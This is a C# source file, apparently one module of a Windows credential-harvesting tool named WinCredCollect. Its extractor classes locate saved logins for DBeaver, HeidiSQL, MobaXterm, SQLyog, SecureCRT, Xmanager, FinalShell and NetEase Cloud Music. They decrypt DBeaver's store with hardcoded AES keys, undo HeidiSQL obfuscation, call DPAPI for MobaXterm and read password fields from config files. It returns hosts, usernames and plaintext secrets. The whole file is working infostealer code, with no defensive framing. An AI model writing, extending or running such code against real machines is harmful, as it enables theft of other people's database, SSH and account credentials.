using System;
using System.Collections;
using System.Collections.Generic;
using System.IO;
using System.Linq;
using System.Security.Cryptography;
using System.Text;
using System.Xml;
using Microsoft.Win32;
using WinCredCollect.Core;
using WinCredCollect.Crypto;
using WinCredCollect.IO;

namespace WinCredCollect.Apps
{
    public sealed class DBeaverExtractor : IExtractor
    {
        public string Name => "dbeaver";

        private static string CredPath => Path.Combine(
            Environment.GetFolderPath(Environment.SpecialFolder.ApplicationData),
            @"DBeaverData\workspace6\General\.dbeaver\credentials-config.json");

        public bool CanRun() => File.Exists(CredPath);

        public ExtractResult Extract()
        {
            var list = new List<object>();
            try
            {
                var bytes = File.ReadAllBytes(CredPath);
                string json = null;
                Exception last = null;
                var iv = new byte[16]; // zero IV

                // DefaultSecureStorage: AES-128-CBC, fixed key (hex), plaintext has 16-byte prefix
                foreach (var keyHex in new[]
                {
                    "babb4a9f774ab853c96c2d653dfe544a",
                    "babb4a9f774ab853c96c2d653e08e01a",
                    "babb4a9f774ab853c96c2d795f0f7c6d"
                })
                {
                    var k = Hex(keyHex);
                    if (k.Length != 16 && k.Length != 24 && k.Length != 32) continue;
                    foreach (var skip in new[] { 0, 16 })
                    {
                        if (bytes.Length <= skip || ((bytes.Length - skip) % 16) != 0) continue;
                        try
                        {
                            using (var aes = Aes.Create())
                            {
                                aes.Mode = CipherMode.CBC;
                                aes.Padding = PaddingMode.PKCS7;
                                aes.Key = k;
                                aes.IV = iv;
                                using (var dec = aes.CreateDecryptor())
                                {
                                    var pt = dec.TransformFinalBlock(bytes, skip, bytes.Length - skip);
                                    var text = Encoding.UTF8.GetString(pt);
                                    var idx = text.IndexOf('{');
                                    if (idx < 0) continue;
                                    json = text.Substring(idx);
                                    if (SimpleJson.ParseObject(json) == null) continue;
                                    goto parsed;
                                }
                            }
                        }
                        catch (Exception ex) { last = ex; }
                    }
                }
                return ExtractResult.Fail(Name, last?.Message ?? "decrypt failed");
            parsed:
                var root = SimpleJson.ParseObject(json);
                foreach (var key in root.Keys)
                {
                    var propVal = root[key] as Dictionary<string, object>;
                    if (propVal == null) continue;
                    var cred = SimpleJson.GetObject(propVal, "#connection") ?? propVal;
                    list.Add(new AppCredential
                    {
                        App = "DBeaver",
                        Host = SimpleJson.GetString(cred, "host") ?? "",
                        Port = SimpleJson.GetString(cred, "port") ?? Convert.ToString(SimpleJson.Get(cred, "port") ?? ""),
                        User = SimpleJson.GetString(cred, "user") ?? "",
                        Secret = SimpleJson.GetString(cred, "password") ?? "",
                        Extra = key
                    });
                }
            }
            catch (Exception ex)
            {
                return ExtractResult.Fail(Name, ex.Message);
            }
            return ExtractResult.Ok(Name, list);
        }

        private static byte[] Hex(string h)
        {
            var b = new byte[h.Length / 2];
            for (int i = 0; i < b.Length; i++) b[i] = Convert.ToByte(h.Substring(i * 2, 2), 16);
            return b;
        }
    }

    public sealed class HeidiSqlExtractor : IExtractor
    {
        public string Name => "heidisql";

        public bool CanRun()
        {
            using (var k = Registry.CurrentUser.OpenSubKey(@"Software\HeidiSQL\Servers"))
                return k != null;
        }

        public ExtractResult Extract()
        {
            var list = new List<object>();
            using (var root = Registry.CurrentUser.OpenSubKey(@"Software\HeidiSQL\Servers"))
            {
                if (root == null) return ExtractResult.Ok(Name, list);
                foreach (var name in root.GetSubKeyNames())
                {
                    using (var s = root.OpenSubKey(name))
                    {
                        if (s == null) continue;
                        var host = Convert.ToString(s.GetValue("Host", ""));
                        var user = Convert.ToString(s.GetValue("User", ""));
                        var pass = Convert.ToString(s.GetValue("Password", ""));
                        list.Add(new AppCredential
                        {
                            App = "HeidiSQL",
                            Host = host,
                            User = user,
                            Secret = DecryptHeidi(pass),
                            Extra = name
                        });
                    }
                }
            }
            return ExtractResult.Ok(Name, list);
        }

        // HeidiSQL stores passwords as hex-encoded with simple obfuscation
        private static string DecryptHeidi(string hex)
        {
            if (string.IsNullOrEmpty(hex)) return "";
            try
            {
                var bytes = new byte[hex.Length / 2];
                for (int i = 0; i < bytes.Length; i++)
                    bytes[i] = Convert.ToByte(hex.Substring(i * 2, 2), 16);
                // Shift decode used by HeidiSQL
                for (int i = 0; i < bytes.Length; i++)
                    bytes[i] = (byte)(bytes[i] ^ 145);
                return Encoding.UTF8.GetString(bytes);
            }
            catch { return hex; }
        }
    }

    public sealed class MobaXtermExtractor : IExtractor
    {
        public string Name => "mobaxterm";

        private static string IniPath
        {
            get
            {
                var candidates = new[]
                {
                    Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.ApplicationData), @"MobaXterm\MobaXterm.ini"),
                    Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.MyDocuments), @"MobaXterm\MobaXterm.ini")
                };
                return candidates.FirstOrDefault(File.Exists);
            }
        }

        public bool CanRun() => IniPath != null;

        public ExtractResult Extract()
        {
            var list = new List<object>();
            var path = IniPath;
            try
            {
                var lines = File.ReadAllLines(path);
                string section = "";
                foreach (var raw in lines)
                {
                    var line = raw.Trim();
                    if (line.StartsWith("[") && line.EndsWith("]"))
                    {
                        section = line.Substring(1, line.Length - 2);
                        continue;
                    }
                    if (string.Equals(section, "Passwords", StringComparison.OrdinalIgnoreCase) ||
                        string.Equals(section, "Credentials", StringComparison.OrdinalIgnoreCase))
                    {
                        var idx = line.IndexOf('=');
                        if (idx <= 0) continue;
                        var name = line.Substring(0, idx);
                        var enc = line.Substring(idx + 1);
                        list.Add(new AppCredential
                        {
                            App = "MobaXterm",
                            Host = name,
                            User = "",
                            Secret = DecryptMoba(enc),
                            Extra = section
                        });
                    }
                }
            }
            catch (Exception ex)
            {
                return ExtractResult.Fail(Name, ex.Message);
            }
            return ExtractResult.Ok(Name, list);
        }

        // MobaXterm uses DPAPI-wrapped or custom cipher; try DPAPI base64 first
        private static string DecryptMoba(string enc)
        {
            if (string.IsNullOrEmpty(enc)) return "";
            try
            {
                var bytes = Convert.FromBase64String(enc);
                var pt = Dpapi.Unprotect(bytes);
                if (pt != null) return Encoding.UTF8.GetString(pt);
            }
            catch { /* not DPAPI */ }
            return enc; // leave ciphertext for offline analysis if custom cipher
        }
    }

    public sealed class SqlyogExtractor : IExtractor
    {
        public string Name => "sqlyog";

        public bool CanRun()
        {
            var dir = Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.ApplicationData), "SQLyog");
            return Directory.Exists(dir) && Directory.GetFiles(dir, "*.xml", SearchOption.TopDirectoryOnly).Length > 0;
        }

        public ExtractResult Extract()
        {
            var list = new List<object>();
            var dir = Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.ApplicationData), "SQLyog");
            foreach (var file in Directory.GetFiles(dir, "*.xml"))
            {
                try
                {
                    var doc = new XmlDocument();
                    doc.Load(file);
                    foreach (XmlNode n in doc.SelectNodes("//connection") ?? doc.SelectNodes("//*[@host]"))
                    {
                        if (n == null) continue;
                        list.Add(new AppCredential
                        {
                            App = "SQLyog",
                            Host = Attr(n, "host") ?? Attr(n, "Host"),
                            User = Attr(n, "user") ?? Attr(n, "User"),
                            Secret = Attr(n, "password") ?? Attr(n, "Password") ?? "",
                            Extra = Path.GetFileName(file)
                        });
                    }
                }
                catch { /* ignore */ }
            }
            return ExtractResult.Ok(Name, list);
        }

        private static string Attr(XmlNode n, string name)
        {
            return n.Attributes?[name]?.Value ?? n[name]?.InnerText;
        }
    }

    public sealed class SecureCrtExtractor : IExtractor
    {
        public string Name => "securecrt";

        public bool CanRun()
        {
            var dir = Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.ApplicationData), "VanDyke", "Config", "Sessions");
            return Directory.Exists(dir);
        }

        public ExtractResult Extract()
        {
            var list = new List<object>();
            var dir = Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.ApplicationData), "VanDyke", "Config", "Sessions");
            foreach (var file in Directory.GetFiles(dir, "*.ini", SearchOption.AllDirectories))
            {
                try
                {
                    string host = null, user = null, pass = null;
                    foreach (var line in File.ReadAllLines(file))
                    {
                        if (line.StartsWith("Hostname=", StringComparison.OrdinalIgnoreCase)) host = line.Substring(9).Trim('"');
                        else if (line.StartsWith("Username=", StringComparison.OrdinalIgnoreCase)) user = line.Substring(9).Trim('"');
                        else if (line.IndexOf("Password V2=", StringComparison.OrdinalIgnoreCase) >= 0 ||
                                 line.IndexOf("Password=", StringComparison.OrdinalIgnoreCase) >= 0)
                        {
                            var i = line.IndexOf('=');
                            if (i > 0) pass = line.Substring(i + 1).Trim().Trim('"');
                        }
                    }
                    if (!string.IsNullOrEmpty(host) || !string.IsNullOrEmpty(user))
                    {
                        list.Add(new AppCredential
                        {
                            App = "SecureCRT",
                            Host = host ?? "",
                            User = user ?? "",
                            Secret = pass ?? "",
                            Extra = Path.GetFileNameWithoutExtension(file)
                        });
                    }
                }
                catch { /* ignore */ }
            }
            return ExtractResult.Ok(Name, list);
        }
    }

    public sealed class XmanagerExtractor : IExtractor
    {
        public string Name => "xmanager";

        public bool CanRun()
        {
            var dir = Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.MyDocuments), "NetSarang Computer");
            return Directory.Exists(dir);
        }

        public ExtractResult Extract()
        {
            var list = new List<object>();
            var root = Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.MyDocuments), "NetSarang Computer");
            foreach (var file in Directory.GetFiles(root, "*.xsh", SearchOption.AllDirectories)
                .Concat(Directory.GetFiles(root, "*.xfp", SearchOption.AllDirectories)))
            {
                try
                {
                    string host = null, user = null, pass = null;
                    foreach (var line in File.ReadAllLines(file))
                    {
                        if (line.StartsWith("Host=", StringComparison.OrdinalIgnoreCase)) host = line.Substring(5);
                        else if (line.StartsWith("UserName=", StringComparison.OrdinalIgnoreCase)) user = line.Substring(9);
                        else if (line.StartsWith("Password=", StringComparison.OrdinalIgnoreCase)) pass = line.Substring(9);
                    }
                    list.Add(new AppCredential
                    {
                        App = "Xmanager",
                        Host = host ?? "",
                        User = user ?? "",
                        Secret = pass ?? "",
                        Extra = Path.GetFileName(file)
                    });
                }
                catch { /* ignore */ }
            }
            return ExtractResult.Ok(Name, list);
        }
    }

    public sealed class FinalShellExtractor : IExtractor
    {
        public string Name => "finalshell";

        public bool CanRun()
        {
            var dir = Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.LocalApplicationData), "finalshell", "conn");
            return Directory.Exists(dir);
        }

        public ExtractResult Extract()
        {
            var list = new List<object>();
            var dir = Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.LocalApplicationData), "finalshell", "conn");
            foreach (var file in Directory.GetFiles(dir, "*.json", SearchOption.AllDirectories))
            {
                try
                {
                    var o = SimpleJson.ParseObject(File.ReadAllText(file));
                    if (o == null) continue;
                    list.Add(new AppCredential
                    {
                        App = "FinalShell",
                        Host = SimpleJson.GetString(o, "host") ?? "",
                        Port = Convert.ToString(SimpleJson.Get(o, "port") ?? ""),
                        User = SimpleJson.GetString(o, "user_name") ?? SimpleJson.GetString(o, "userName") ?? "",
                        Secret = SimpleJson.GetString(o, "password") ?? "",
                        Extra = Path.GetFileName(file)
                    });
                }
                catch { /* ignore */ }
            }
            return ExtractResult.Ok(Name, list);
        }
    }

    public sealed class NeteaseCloudMusicExtractor : IExtractor
    {
        public string Name => "neteasecloudmusic";

        public bool CanRun()
        {
            var p = Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.LocalApplicationData),
                @"NetEase\CloudMusic\info");
            return File.Exists(p);
        }

        public ExtractResult Extract()
        {
            var list = new List<object>();
            var p = Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.LocalApplicationData),
                @"NetEase\CloudMusic\info");
            try
            {
                var text = File.ReadAllText(p);
                list.Add(new AppCredential { App = "NeteaseCloudMusic", Extra = "info", Secret = text.Length > 200 ? text.Substring(0, 200) + "..." : text });
            }
            catch (Exception ex) { return ExtractResult.Fail(Name, ex.Message); }
            return ExtractResult.Ok(Name, list);
        }
    }
}
